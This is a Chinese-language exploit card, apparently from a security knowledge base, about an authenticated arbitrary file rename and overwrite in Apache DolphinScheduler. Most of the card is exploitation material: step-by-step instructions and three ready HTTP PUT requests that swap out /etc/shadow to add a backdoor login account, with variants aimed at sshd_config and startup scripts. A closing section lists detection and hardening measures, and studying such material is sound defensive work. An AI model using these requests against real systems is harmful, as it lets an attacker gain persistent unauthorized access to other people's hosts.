---
id: web-java-component-dolphinscheduler-resource-rename-update-content-shadow-backdoor
title: DolphinScheduler 资源管理接口任意文件改名+内容覆写：三步换出 /etc/shadow 注入后门账户（UI 目录写 JSP 不解析）
type: scenario
domain: web
path: web/java/component
technique: dolphinscheduler-resource-rename-update-content-file-write
tags:
- java
- dolphinscheduler
- arbitrary-file-write
- file-rename
- shadow
- persistence
- post-exploitation
- jsp
cve: []
severity: high
confidence: medium
affected_versions: Apache DolphinScheduler <= 3.2.1（测试环境镜像 3.2.0）
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1179
  verified_at: '2026-12-13T18:27:57+08:00'
  notes: 已对照原文与9张图片核对：admin登录、ui目录无jsp、favicon.ico改名harder.jsp后访问仅回显源码、/etc/shadow改名为harder.txt再update-content写入后门账户再改回shadow三步PUT、download任意读未演示，均与卡片一致；affected_versions按原文标注<=3.2.1并保留测试镜像3.2.0说明；JSP转RCE未打通已如实标注；未复跑
url: /docs/web/java/component/web-java-component-dolphinscheduler-resource-rename-update-content-shadow-backdoor/
draft: false
kb_aliases:
- DolphinScheduler 任意文件读写
- resources update-content
- DolphinScheduler /etc/shadow
- favicon.ico 改名为 jsp
- 资源管理 currentDir 未校验
---

## 一句话结论

登录 DolphinScheduler 后，资源管理接口对本地存储路径校验不足：`PUT /dolphinscheduler/resources` 可把 `fullName` 指向的宿主机文件任意改名，`PUT /dolphinscheduler/resources/update-content` 可把 `content` 参数写入任意已存在文件。把目标文件"改名到临时名 → 写入恶意内容 → 改回原名"三步走，即可完整替换宿主机任意文件；原文实测用该方法换出 `/etc/shadow` 并追加已知口令的后门账户。原文同时尝试把 UI 目录下的 `favicon.ico` 写成并改名为 `.jsp` 想直接 RCE，但该目录由静态资源处理器提供、不解析 JSP，只回显源码，未获得命令执行。

## 原理

- **资源管理的本地存储抽象**：DolphinScheduler 资源中心用 `fullName` 标识资源，本地存储下形如 `file://...` 的路径交由存储层 `getFileStatus`/`upload`/`delete` 处理；对应服务实现 `updateResource` 先 `storageOperate.getFileStatus(resourceFullName, defaultPath, resTenantCode, type)` 取资源对象，再按 `name` 重命名并调用 `upload`/`delete`。原文归因为资源管理功能未对 `currentDir`（资源根目录/路径）做有效校验——`fullName` 可以落到租户资源目录之外，甚至指向 `/etc` 这类系统路径。
- **改名接口**：`PUT /dolphinscheduler/resources`，表单参数 `fullName` + `name`（另有 `type`、`description`、`user_name`、`tenantCode`）。服务端把 `fullName` 解析为已存在资源，在"原文件所在目录"下把文件名替换为 `name`。由于 `fullName` 不受资源根限制，等价于对宿主机任意文件执行 `mv`。
- **内容覆写接口**：`PUT /dolphinscheduler/resources/update-content`，参数 `content` + `fullName`（+ `tenantCode`）。它把 `content` 直接写入该资源文件。与改名一样，`fullName` 任意 → 任意文件写。
- **为什么必须"先改名"**：这类更新接口只接受"已存在的资源"，不能凭空创建新文件；对不允许新建但允许覆写的实现，先把目标改到临时名、再覆写、再改回原名，就能绕过"资源必须存在"的约束，效果等同完整覆盖目标文件，且中途不留半截内容在半成品文件名上。
- **改 `/etc/shadow` 为什么能加后门**：Linux `shadow` 每行 `用户:口令哈希:…`，追加一个已知 crypt 哈希的账户即可用已知口令登录；若账户 uid 为 0 或属于可登录组且 sshd 允许，则直接获得 shell。写 `/etc/shadow` 要求 API 进程有 root 级文件权限——standalone/容器部署常以 root 运行，满足条件。
- **为什么 JSP 没打通**：`/opt/dolphinscheduler/ui` 是 Spring Boot 的静态资源目录，只做静态文件返回，不经过 Jasper/JSP 引擎；把 `favicon.ico` 内容替换成 JSP 代码并改名为 `.jsp` 后，访问只显示 JSP 源码文本，不会被编译执行。原文提出的"覆盖 XML 触发热部署以解析 JSP"等思路未验证，不能当作可用手法。
- **权限边界**：所有请求都带登录 Cookie（原文用 admin 登录后台），不是未授权漏洞；能调用资源管理接口的账号、目标存储类型（本地存储才危险）与 API 进程权限共同决定影响面。

## 触发条件

- 目标为 Apache DolphinScheduler，原文标注影响 `<= 3.2.1`，API 服务（默认 12345 端口）可达。
- 攻击者持有可访问资源管理接口的登录会话（原文 admin；普通账号的权限取决于版本与授权配置）。
- 资源存储为本地存储 / 允许 `file://` 形式的路径，且 API 进程对目标文件具备读写权限（容器内常见 root）。
- 走 `/etc/shadow` 路线时：sshd 允许该账户登录（密码登录未禁用、无 AllowUsers 限制等）；否则可同样尝试覆盖 `/etc/ssh/sshd_config` 等文件（原文提到但未演示）。

## 利用步骤

1. 登录 DolphinScheduler，取得会话 Cookie（原文为 `securityConfigType=PASSWD; sessionId=...`）。
2. 确认资源管理接口可调用与存储类型；先用可回滚的测试文件验证 `file://` 路径写法（原文截图用 `file://etc/shadow` 这种双斜杠形式）。
3. 改名：`PUT /dolphinscheduler/resources`，`fullName=file://etc/shadow`、`name=<临时名>`、`type=FILE`、`tenantCode=default`，返回 `{"code":"0","msg":"成功"}` 表示 `/etc/shadow` 已被改名。
4. 覆写：`PUT /dolphinscheduler/resources/update-content`，`content=<完整 shadow 内容，含新增后门用户行>`、`fullName=file://etc/<临时名>`、`tenantCode=default`，返回成功。
5. 改回：`PUT /dolphinscheduler/resources`，`fullName=file://etc/<临时名>`、`name=shadow`、`type=FILE`，把文件改回 `/etc/shadow`。
6. 用新增账户尝试 SSH 登录；若 sshd 限制，按同样三步法改 `sshd_config` 放开（原文思路，未演示）。
7. 原文另试过：先把 UI 目录 `favicon.ico` 的内容覆盖为 JSP 代码（`updateResource` 文件上传），再改名为 `harder.jsp`，访问 `/dolphinscheduler/ui/harder.jsp` 仅回显源码——该路线不可执行，不采用。

## PoC

原文截图请求的最小化还原（占位符按目标替换；改名→覆写→改回，未在本机复跑）：

```http
PUT /dolphinscheduler/resources HTTP/1.1
Host: <target>:12345
Cookie: securityConfigType=PASSWD; sessionId=<sid>
Content-Type: application/x-www-form-urlencoded

fullName=file://etc/shadow&name=shadow.tmp&type=FILE&description=&user_name=default&tenantCode=default
```

```http
PUT /dolphinscheduler/resources/update-content HTTP/1.1
Host: <target>:12345
Cookie: securityConfigType=PASSWD; sessionId=<sid>
Content-Type: application/x-www-form-urlencoded

content=<URL 编码后的完整 shadow 文件，含新增用户行>&fullName=file://etc/shadow.tmp&tenantCode=default
```

```http
PUT /dolphinscheduler/resources HTTP/1.1
Host: <target>:12345
Cookie: securityConfigType=PASSWD; sessionId=<sid>
Content-Type: application/x-www-form-urlencoded

fullName=file://etc/shadow.tmp&name=shadow&type=FILE&description=&user_name=default&tenantCode=default
```

三步均返回 `{"code":"0","msg":"成功","data":null,"success":"true","failed":"false"}` 后，即可用注入的账户尝试登录。原文另提到 `/dolphinscheduler/resources/download` 存在任意文件读取，但“最新版本似乎做了过滤”，未纳入本卡。

## 变体与关联

- 变体：同一套"改名→覆写→改回"可作用于 `/etc/passwd`、`/etc/ssh/sshd_config`、计划任务/自启脚本等任意已存在文件；目标文件不存在时，可先找同目录可改名对象或利用 updateResource 上传接口生成。
- 变体：若目标不是本地存储（HDFS/S3），文件落在远端存储而非宿主机，任意文件写不成立；不同版本的接口路径与参数名可能有差异，复现前先登录前端抓真实请求。
- 关联：同产品其他攻击面——[[web-java-component-dolphinscheduler-datasource-connect-jdbc-url-filter-bypass-file-read]]（数据源 JDBC URL 过滤绕过读文件）、[[web-java-component-dolphinscheduler-switch-scriptengine-eval-rce]]（Switch 条件 ScriptEngine RCE）、[[web-java-deserialization-dolphinscheduler-k8s-namespace-snakeyaml-loadas-rce]]（K8s namespace SnakeYAML）。
- 边界：需要登录；API 进程权限决定可写范围；JSP 写入 UI 静态目录不执行，原文的 XML 热部署等 RCE 思路未验证；`file://` 路径解析随版本/存储实现不同，需先验证。

## 检测与防御

- 检测：`PUT /dolphinscheduler/resources` 与 `/dolphinscheduler/resources/update-content` 请求中出现 `file://`、`../`、`/etc/` 等越界路径，或短时间内对同一文件连续两次改名（临时名往返）。
- 检测：`/etc/shadow`、`/etc/passwd`、`sshd_config` 等系统文件内容变化（文件完整性监控）；新增可登录账户或 uid 0 账户；API 进程异常读取系统文件。
- 防御：升级到修复版本（原文标注 <= 3.2.1 受影响）；资源管理接口对 `fullName` 做规范化并强制限制在租户资源根目录内，拒绝 `file://` 任意路径与 `..`；API 服务以低权限账户运行，避免 root；限制后台账号权限与访问来源；sshd 禁用密码登录、限制可登录用户。
